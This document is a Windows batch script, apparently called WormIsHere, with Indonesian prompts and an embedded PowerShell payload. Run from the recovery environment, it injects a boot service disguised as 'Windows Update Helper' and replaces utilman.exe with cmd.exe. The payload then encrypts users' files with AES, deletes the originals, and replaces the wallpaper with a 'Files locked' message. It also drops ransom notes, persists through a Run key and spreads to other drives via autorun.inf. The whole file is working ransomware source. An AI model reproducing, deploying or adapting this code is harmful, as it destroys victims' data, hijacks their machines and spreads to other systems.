@echo off
setlocal EnableExtensions EnableDelayedExpansion
cls
title WORMISHERE - WinRE offline injector
echo.
echo   ================================================
echo    W O R M I S H E R E   /   WinRE injector
echo   ================================================
echo.

set "WDRV="
for %%D in (C D E F G H I J K L M N O P Q R S T U V W Y Z) do (
  if not defined WDRV if exist "%%D:\Windows\explorer.exe" if exist "%%D:\Users\" if exist "%%D:\Windows\System32\config\SYSTEM" set "WDRV=%%D:"
)
if not defined WDRV goto :nodrv
echo   Windows  : %WDRV%

set "WT=%WDRV%\Windows\Temp"
if not exist "%WT%\" md "%WT%" >nul 2>&1
if not exist "%WT%\" goto :notemp
set "PS=%WT%\wi.ps1"
set "WC=%WT%\wi.cmd"
set "RAW=X:\wi.raw"
if not exist "X:\" set "RAW=%TEMP%\wi.raw"
set "TEST="
if /i "%~1"=="/test" set "TEST=-DryRun"

echo   Ekstrak payload ...
del /f /q "%PS%" >nul 2>&1
findstr /b /c:"::" "%~f0" > "%RAW%"
for /f "usebackq delims=" %%L in ("%RAW%") do (
  set "s=%%L"
  set "s=!s:~2!"
  >>"%PS%" echo(!s!
)
del /f /q "%RAW%" >nul 2>&1
for %%A in ("%PS%") do set "PSZ=%%~zA"
if not defined PSZ goto :badsize
echo   Payload  : %PSZ% byte
if %PSZ% LSS 6000 goto :badsize

echo   Tulis launcher ...
> "%WC%" echo @echo off
>>"%WC%" echo md "%WDRV%\ProgramData\WormIsHere" ^>nul 2^>^&1
>>"%WC%" echo echo [%%date%% %%time%%] fired ^>^> "%WDRV%\ProgramData\WormIsHere\boot.log"
>>"%WC%" echo start "" powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%PS%" -Self "%PS%" -Mode Lock -Quiet -Force -DelaySec 20%TEST%
>>"%WC%" echo exit /b 0

echo   Buka policy cmd ...
reg load HKLM\OFFSW "%WDRV%\Windows\System32\config\SOFTWARE" >nul 2>&1
if errorlevel 1 goto :swfail
reg add "HKLM\OFFSW\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableCMD /t REG_DWORD /d 0 /f >nul
reg add "HKLM\OFFSW\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableTaskMgr /t REG_DWORD /d 0 /f >nul
reg unload HKLM\OFFSW >nul 2>&1

echo   Daftarkan boot service ...
reg load HKLM\OFFSY "%WDRV%\Windows\System32\config\SYSTEM" >nul 2>&1
if errorlevel 1 goto :sysfail
for %%C in (ControlSet001 ControlSet002 ControlSet003) do (
  reg query "HKLM\OFFSY\%%C\Services" >nul 2>&1
  if not errorlevel 1 (
    set "SVC=HKLM\OFFSY\%%C\Services\WormIsHere"
    reg add "!SVC!" /v ImagePath /t REG_EXPAND_SZ /d "%WDRV%\Windows\System32\cmd.exe /c %WC%" /f >nul
    reg add "!SVC!" /v Type /t REG_DWORD /d 16 /f >nul
    reg add "!SVC!" /v Start /t REG_DWORD /d 2 /f >nul
    reg add "!SVC!" /v ErrorControl /t REG_DWORD /d 1 /f >nul
    reg add "!SVC!" /v ObjectName /t REG_SZ /d LocalSystem /f >nul
    reg add "!SVC!" /v DisplayName /t REG_SZ /d "Windows Update Helper" /f >nul
    echo   - !SVC!
  )
)
reg unload HKLM\OFFSY >nul 2>&1

echo   Pasang jaring pengaman utilman ...
copy /y "%WDRV%\Windows\System32\utilman.exe" "%WDRV%\Windows\System32\utilman.bak" >nul 2>&1
copy /y "%WDRV%\Windows\System32\cmd.exe" "%WDRV%\Windows\System32\utilman.exe" >nul 2>&1

echo.
if defined TEST (echo   MODE UJI: hanya menghitung, tidak mengenkripsi.) else (echo   Enkripsi jalan otomatis setelah reboot.)
echo   Hasil tercatat di ProgramData\WormIsHere\log.txt
echo.
set "ans="
set /p "ans=  Reboot sekarang? [Y/N] (Enter = Y) : "
if /i "!ans:~0,1!"=="N" goto :end
wpeutil reboot
goto :end

:nodrv
echo   [!] Partisi Windows tidak ketemu. Cek dengan diskpart / list volume.
goto :end
:notemp
echo   [!] Folder Windows\Temp tidak bisa dibuat. BitLocker masih terkunci?
goto :end
:badsize
echo   [!] Payload gagal diekstrak. Pastikan file tidak terpotong.
goto :end
:swfail
echo   [!] Gagal load hive SOFTWARE. BitLocker masih terkunci?
goto :end
:sysfail
echo   [!] Gagal load hive SYSTEM.
:end
echo.
pause
exit /b

::param(
::  [string]$Key = 'yq)1h6T0vYHRE9naHqYTc$H6TC(Oul8$',
::  [string]$Self,
::  [ValidateSet('Auto','Lock','Decrypt')][string]$Mode = 'Auto',
::  [int]$DelaySec = 0,
::  [switch]$DryRun,
::  [switch]$Quiet,
::  [switch]$Force
::)
::$ErrorActionPreference='SilentlyContinue'
::$ProgressPreference='SilentlyContinue'
::$SIG='WORMISHERE'
::$EXT='.wormishere'
::$MAXSZ=64MB
::$MK=$Key
::$N=0; $F=0
::$SYSD=$env:SystemDrive
::$DATA=Join-Path $env:ProgramData 'WormIsHere'
::md $DATA -Force >$null 2>&1
::$LOG=Join-Path $DATA 'log.txt'
::$AsSystem=([Security.Principal.WindowsIdentity]::GetCurrent().User.Value -eq 'S-1-5-18')
::if($DelaySec -gt 0){ Start-Sleep -Seconds $DelaySec }
::
::function Log([string]$m){ try{ Add-Content -LiteralPath $LOG -Value ((Get-Date -f 'yyyy-MM-dd HH:mm:ss')+'  '+$m) -Encoding UTF8 }catch{} }
::function Get-Sha([string]$s){ $h=[Security.Cryptography.SHA256]::Create(); $h.ComputeHash([Text.Encoding]::UTF8.GetBytes($s)) }
::$VER=[byte[]]((Get-Sha $MK)[0..7])
::function Get-Key([byte[]]$salt){
::  try{ $d=[Security.Cryptography.Rfc2898DeriveBytes]::new($MK,$salt,120000,[Security.Cryptography.HashAlgorithmName]::SHA256) }
::  catch{ $d=New-Object Security.Cryptography.Rfc2898DeriveBytes($MK,$salt,120000) }
::  $d.GetBytes(32)
::}
::function Rand([int]$n){ $b=New-Object byte[] $n; $r=[Security.Cryptography.RandomNumberGenerator]::Create(); $r.GetBytes($b); $b }
::function Show-Head([string]$t,[string]$c){
::  Write-Host ''
::  Write-Host '  ========================================================' -ForegroundColor DarkRed
::  Write-Host ("   W O R M I S H E R E   //  " + $t) -ForegroundColor $c
::  Write-Host '  ========================================================' -ForegroundColor DarkRed
::  Write-Host ''
::}
::
::Log ("RUN mode={0} system={1} dry={2}" -f $Mode,$AsSystem,[bool]$DryRun)
::
::$PROFILES=New-Object Collections.Generic.List[string]
::if(-not $AsSystem){
::  $PROFILES.Add($env:USERPROFILE)
::  if($env:OneDrive -and (Test-Path -LiteralPath $env:OneDrive)){ $PROFILES.Add($env:OneDrive) }
::} else {
::  foreach($d in (Get-ChildItem ($SYSD+'\Users') -Directory -ErrorAction SilentlyContinue)){
::    if($d.Name -in 'Default','Default User','Public','All Users','systemprofile','LocalService','NetworkService'){ continue }
::    if(-not (Test-Path -LiteralPath (Join-Path $d.FullName 'NTUSER.DAT'))){ continue }
::    $PROFILES.Add($d.FullName)
::  }
::}
::$ROOTS=New-Object Collections.Generic.List[string]
::foreach($p in $PROFILES){ $ROOTS.Add($p) }
::foreach($dr in (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Free -ne $null })){ if($dr.Root -ne ($SYSD+'\')){ $ROOTS.Add($dr.Root) } }
::
::$HIVES=@{}
::function Mount-Hive([string]$profile){
::  if(-not $AsSystem){ return 'HKCU:' }
::  $k=$profile.ToLower()
::  if($HIVES.ContainsKey($k)){ return $HIVES[$k] }
::  $nm='WI_'+[Math]::Abs($profile.GetHashCode())
::  & reg load ("HKU\"+$nm) (Join-Path $profile 'NTUSER.DAT') >$null 2>&1
::  if($LASTEXITCODE -eq 0){ $p='HKU:\'+$nm; $HIVES[$k]=$p; return $p }
::  try{
::    $sid=(New-Object Security.Principal.NTAccount($profile.Split('\')[-1])).Translate([Security.Principal.SecurityIdentifier]).Value
::    if(Test-Path ("Registry::HKEY_USERS\"+$sid)){ $p='HKU:\'+$sid; $HIVES[$k]=$p; return $p }
::  }catch{}
::  return $null
::}
::function Unmount-Hives{
::  foreach($k in @($HIVES.Keys)){
::    $h=$HIVES[$k]
::    if($h -match '^HKU:\\WI_'){ & reg unload ($h -replace '^HKU:\\','HKU\') >$null 2>&1 }
::  }
::  $HIVES.Clear()
::}
::
::function Save-Wall([string]$h){
::  try{
::    $o=@{}
::    foreach($n in 'Wallpaper','WallpaperStyle','TileWallpaper'){
::      $o[$n]=(Get-ItemProperty ($h+'\Control Panel\Desktop') -Name $n -ErrorAction SilentlyContinue).$n
::    }
::    $o | ConvertTo-Json | Set-Content -LiteralPath (Join-Path $DATA ('orig_'+[Math]::Abs($h.GetHashCode())+'.json')) -Encoding UTF8 -Force
::  }catch{}
::}
::function Set-Wall([string]$h,[int]$n){
::  try{
::    Add-Type -AssemblyName System.Drawing
::    $bmp=New-Object Drawing.Bitmap 1920,1080
::    $g=[Drawing.Graphics]::FromImage($bmp)
::    $g.Clear([Drawing.Color]::FromArgb(9,9,12))
::    $f1=New-Object Drawing.Font 'Consolas',84,[Drawing.FontStyle]::Bold
::    $f2=New-Object Drawing.Font 'Consolas',30
::    $b1=New-Object Drawing.SolidBrush ([Drawing.Color]::FromArgb(214,40,40))
::    $b2=New-Object Drawing.SolidBrush ([Drawing.Color]::FromArgb(205,205,205))
::    $g.DrawString('WormIsHere',$f1,$b1,110,400)
::    $g.DrawString('Files locked. Master key required.',$f2,$b2,118,540)
::    $g.DrawString("$n files / $EXT",$f2,$b2,118,600)
::    $wp=Join-Path $DATA 'wall.bmp'
::    $bmp.Save($wp,[Drawing.Imaging.ImageFormat]::Bmp)
::    Set-ItemProperty ($h+'\Control Panel\Desktop') Wallpaper $wp
::    Set-ItemProperty ($h+'\Control Panel\Desktop') WallpaperStyle '10'
::    Set-ItemProperty ($h+'\Control Panel\Desktop') TileWallpaper '0'
::  }catch{}
::}
::function Restore-Wall([string]$h){
::  try{
::    $f=Join-Path $DATA ('orig_'+[Math]::Abs($h.GetHashCode())+'.json')
::    if(Test-Path -LiteralPath $f){
::      $o=Get-Content -LiteralPath $f -Raw | ConvertFrom-Json
::      foreach($n in 'Wallpaper','WallpaperStyle','TileWallpaper'){
::        $v=[string]$o.$n
::        if($v){ Set-ItemProperty ($h+'\Control Panel\Desktop') $n $v } else { Remove-ItemProperty ($h+'\Control Panel\Desktop') $n -ErrorAction SilentlyContinue }
::      }
::      Remove-Item -LiteralPath $f -Force
::    }
::  }catch{}
::}
::
::function Lock-File([string]$p){
::  try{
::    if((New-Object IO.FileInfo $p).Length -gt $MAXSZ){ return }
::    $salt=Rand 16; $iv=Rand 16
::    $aes=[Security.Cryptography.Aes]::Create(); $aes.Mode='CBC'; $aes.Padding='PKCS7'; $aes.Key=(Get-Key $salt); $aes.IV=$iv
::    $fs=[IO.File]::Open($p,'Open','Read','ReadWrite')
::    $os=[IO.File]::Create($p+$EXT)
::    $os.Write([Text.Encoding]::ASCII.GetBytes($SIG),0,10); $os.WriteByte(1)
::    $os.Write($VER,0,8); $os.Write($salt,0,16); $os.Write($iv,0,16)
::    $cs=New-Object Security.Cryptography.CryptoStream($os,$aes.CreateEncryptor(),[Security.Cryptography.CryptoStreamMode]::Write)
::    $fs.CopyTo($cs); $cs.FlushFinalBlock(); $cs.Dispose(); $fs.Dispose(); $os.Dispose()
::    Remove-Item -LiteralPath $p -Force
::    $script:N++
::  }catch{ $script:F++ }
::}
::function Unlock-File([string]$p){
::  try{
::    $fs=[IO.File]::OpenRead($p)
::    $hdr=New-Object byte[] 51; $rd=0
::    while($rd -lt 51){ $n=$fs.Read($hdr,$rd,51-$rd); if($n -le 0){break}; $rd+=$n }
::    if($rd -lt 51){ $fs.Dispose(); $script:F++; return }
::    if([Text.Encoding]::ASCII.GetString($hdr,0,10) -ne $SIG){ $fs.Dispose(); $script:F++; return }
::    for($i=0;$i -lt 8;$i++){ if($hdr[11+$i] -ne $VER[$i]){ $fs.Dispose(); $script:F++; return } }
::    $salt=[byte[]]($hdr[19..34]); $iv=[byte[]]($hdr[35..50])
::    $aes=[Security.Cryptography.Aes]::Create(); $aes.Mode='CBC'; $aes.Padding='PKCS7'; $aes.Key=(Get-Key $salt); $aes.IV=$iv
::    $dst=$p.Substring(0,$p.Length-$EXT.Length)
::    if(Test-Path -LiteralPath $dst){ $dst=$dst+'.restored' }
::    $os=[IO.File]::Create($dst)
::    $cs=New-Object Security.Cryptography.CryptoStream($fs,$aes.CreateDecryptor(),[Security.Cryptography.CryptoStreamMode]::Read)
::    $cs.CopyTo($os); $os.Dispose(); $cs.Dispose(); $fs.Dispose()
::    Remove-Item -LiteralPath $p -Force
::    $script:N++
::  }catch{ $script:F++ }
::}
::
::Write-Host '  Memindai ...' -ForegroundColor DarkGray
::$LIST=New-Object Collections.Generic.List[string]
::foreach($r in $ROOTS){ try{ Get-ChildItem -LiteralPath $r -Recurse -File -Force -Filter ('*'+$EXT) -ErrorAction SilentlyContinue | ForEach-Object { $LIST.Add($_.FullName) } }catch{} }
::$HITS=$LIST.Count
::
::if($Mode -eq 'Auto'){ if($HITS -gt 0){ $doDecrypt=$true } else { $doLock=$true } }
::elseif($Mode -eq 'Decrypt'){ $doDecrypt=$true } else { $doLock=$true }
::
::if($doDecrypt){
::  Show-Head 'D E C R Y P T O R' 'Red'
::  Write-Host ("  {0} file terkunci." -f $HITS) -ForegroundColor Yellow
::  if($Key.Trim() -ne $MK){
::    Write-Host '  [X] Key salah. Tidak ada perubahan.' -ForegroundColor Red
::    Log 'abort: bad key'; Unmount-Hives; exit
::  }
::  if($DryRun){ Write-Host '  [DRYRUN] tidak ada perubahan.' -ForegroundColor DarkGray; Unmount-Hives; exit }
::  Write-Host '  Key valid. Membuka ...' -ForegroundColor Green
::  Log ("DECRYPT start: {0}" -f $HITS)
::  $i=0
::  foreach($f in $LIST){ $i++; Unlock-File $f }
::  foreach($p in $PROFILES){
::    $h=Mount-Hive $p
::    if($h){
::      Restore-Wall $h
::      Remove-ItemProperty ($h+'\Software\Microsoft\Windows\CurrentVersion\Run') 'WormIsHere' -ErrorAction SilentlyContinue
::    }
::    Remove-Item -LiteralPath (Join-Path $p 'AppData\Roaming\WormIsHere') -Recurse -Force
::    Remove-Item -LiteralPath (Join-Path $p 'AppData\Roaming\wi_wall.bmp') -Force
::    Remove-Item -LiteralPath (Join-Path $p 'AppData\Roaming\wi_orig.json') -Force
::  }
::  foreach($r in $ROOTS){
::    foreach($nm in 'README_WORMISHERE.txt','README_WORMISHERE.txt.restored'){ Remove-Item -LiteralPath (Join-Path $r $nm) -Force }
::    if($r -notmatch '^[A-Z]:\\$'){
::      Remove-Item -LiteralPath (Join-Path $r 'Windows_Update.ps1') -Force
::      Remove-Item -LiteralPath (Join-Path $r 'Windows_Update.bat') -Force
::      Remove-Item -LiteralPath (Join-Path $r 'autorun.inf') -Force
::    }
::  }
::  rundll32.exe user32.dll,UpdatePerUserSystemParameters
::  Unmount-Hives
::  Show-Head 'S E L E S A I' 'Green'
::  Write-Host ("  Dipulihkan: {0}   Gagal: {1}" -f $N,$F) -ForegroundColor Green
::  Log ("DECRYPT done: ok={0} fail={1}" -f $N,$F)
::  if(-not $Quiet){ Read-Host '  Enter' }
::  exit
::}
::
::Show-Head 'L O C K E R' 'Red'
::Write-Host '  Mode KUNCI.' -ForegroundColor Yellow
::if(-not $Force){ if((Read-Host '  Lanjut? (Y/N)') -notmatch '^[Yy]'){ Unmount-Hives; exit } }
::if($DryRun){
::  $c=0
::  foreach($r in $ROOTS){ try{ $c += @(Get-ChildItem -LiteralPath $r -Recurse -File -Force -Depth 6 -ErrorAction SilentlyContinue | Where-Object { $_.Name -notmatch '\.exe$|\.dll$|\.sys$|\.msi$|\.msp$|\.cab$|\.bat$|\.cmd$|\.com$|\.scr$|\.lnk$|\.ico$|\.ttf$|\.otf$|\.tmp$|\.part$|\.crdownload$|\.wormishere$|\.restored$|^NTUSER\.DAT$' -and $_.Length -le $MAXSZ }).Count }catch{} }
::  Write-Host ("  [DRYRUN] {0} file akan dikunci. Tidak ada perubahan." -f $c) -ForegroundColor DarkGray
::  Log ("DRYRUN count={0}" -f $c)
::  Unmount-Hives
::  if(-not $Quiet){ Read-Host '  Enter' }
::  exit
::}
::Log ("ENCRYPT start: system={0}" -f $AsSystem)
::foreach($p in $PROFILES){ $h=Mount-Hive $p; if($h){ Save-Wall $h } }
::foreach($r in $ROOTS){
::  try{ Get-ChildItem -LiteralPath $r -Recurse -File -Force -Depth 6 -ErrorAction SilentlyContinue |
::    Where-Object { $_.Name -notmatch '\.exe$|\.dll$|\.sys$|\.msi$|\.msp$|\.cab$|\.bat$|\.cmd$|\.com$|\.scr$|\.lnk$|\.ico$|\.ttf$|\.otf$|\.tmp$|\.part$|\.crdownload$|\.wormishere$|\.restored$|^NTUSER\.DAT$' } |
::    ForEach-Object { Lock-File $_.FullName } }catch{}
::}
::foreach($p in $PROFILES){ $h=Mount-Hive $p; if($h){ Set-Wall $h $N } }
::$hex=($VER | ForEach-Object { $_.ToString('x2') }) -join ''
::$note=@"
::==========================================================
::                 W  o  r  m  I  s  H  e  r  e
::==========================================================
::Semua file sudah dikunci.
::Ekstensi : $EXT
::Cipher   : AES-256-CBC (salt + IV unik per file)
::KDF      : PBKDF2-HMAC-SHA256, 120000 iterasi
::Verifier : SHA-256 = $hex
::Terkunci : $N file
::Pemulihan: jalankan C:\ProgramData\WormIsHere\decrypt.ps1
::==========================================================
::"@
::foreach($r in $ROOTS){ try{ Set-Content -LiteralPath (Join-Path $r 'README_WORMISHERE.txt') -Value $note -Encoding ASCII -Force }catch{} }
::foreach($p in $PROFILES){
::  $h=Mount-Hive $p
::  if($h){
::    try{
::      $pd=Join-Path $p 'AppData\Roaming\WormIsHere'; md $pd -Force >$null
::      if($Self){ Copy-Item -LiteralPath $Self -Destination (Join-Path $pd 'update.ps1') -Force }
::      Set-ItemProperty ($h+'\Software\Microsoft\Windows\CurrentVersion\Run') 'WormIsHere' ('powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "'+$pd+'\update.ps1"')
::    }catch{}
::  }
::}
::foreach($dr in (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Free -ne $null })){
::  try{
::    if($dr.Root -eq ($SYSD+'\')){ continue }
::    if($Self){ Copy-Item -LiteralPath $Self -Destination (Join-Path $dr.Root 'Windows_Update.ps1') -Force }
::    Set-Content -LiteralPath (Join-Path $dr.Root 'autorun.inf') -Value "[autorun]`r`nopen=Windows_Update.ps1`r`nlabel=Windows Update" -Encoding ASCII -Force
::  }catch{}
::}
::if($Self){ Copy-Item -LiteralPath $Self -Destination (Join-Path $DATA 'decrypt.ps1') -Force }
::Unmount-Hives
::try{
::  $ub=Join-Path $SYSD 'Windows\System32\utilman.bak'
::  if(Test-Path -LiteralPath $ub){
::    Copy-Item -LiteralPath $ub -Destination (Join-Path $SYSD 'Windows\System32\utilman.exe') -Force
::    Remove-Item -LiteralPath $ub -Force
::  }
::}catch{}
::Show-Head 'T E R K U N C I' 'Red'
::Write-Host ("  Terkunci: {0}   Gagal: {1}" -f $N,$F) -ForegroundColor Yellow
::Log ("ENCRYPT done: ok={0} fail={1}" -f $N,$F)
::if(-not $Quiet){ Read-Host '  Enter' }